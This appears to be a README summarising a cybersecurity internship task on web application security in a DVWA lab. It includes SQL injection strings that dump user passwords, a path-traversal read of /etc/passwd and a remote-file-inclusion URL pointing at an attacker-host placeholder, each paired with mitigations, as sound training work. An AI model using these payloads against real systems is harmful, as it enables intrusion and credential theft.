# Task 3: Web Application Security

**Internship:** Cybersecurity & Ethical Hacking — ApexPlanet Software Pvt. Ltd.  
**Timeline:** Days 25–36  
**Lab Environment:** Kali Linux (DVWA & Burp Suite), Ubuntu / Metasploitable

---

## Objective
Identify and exploit OWASP Top 10 vulnerabilities in a controlled lab environment (DVWA), test HTTP traffic and login fuzzing using Burp Suite, configure security headers in Apache, and document practical fixes.

---

## Modules Covered

1. **SQL Injection (SQLi):** Tested injection payloads (`'`, `1' OR '1'='1`, `' UNION SELECT user, password FROM users #`) to extract user records and demonstrated prevention using **Prepared Statements**.
2. **Cross-Site Scripting (XSS):** Executed **Reflected XSS** (via query parameters) and **Stored XSS** (in guestbook input), and documented mitigation using **Input Validation / Output Encoding** and **Content Security Policy (CSP)**.
3. **Cross-Site Request Forgery (CSRF):** Demonstrated a password-change CSRF attack on DVWA (`Low`) and explained **token-based protection** (`user_token` / `SameSite` cookies).
4. **File Inclusion (LFI & RFI):** Tested **Local File Inclusion** (`?page=../../../../../../etc/passwd`) to read local files and **Remote File Inclusion** (`?page=http://<ATTACKER_IP>/rfi_test.txt`) to test remote code execution.
5. **Burp Suite Advanced:** Intercepted and modified login requests via Burp Proxy (`127.0.0.1:8080`) and performed login fuzzing using **Burp Intruder**.
6. **Web Security Headers:** Audited headers with `securityheaders.com` / `curl -I` and configured protective HTTP headers in **Apache** (`mod_headers`).

---

## Deliverables Included
* Security Testing Report (with screenshots)
* Attack scenarios & mitigation notes
* Apache security headers configuration snippet
* ~8-Minute Video Demo (exploitation & fix)
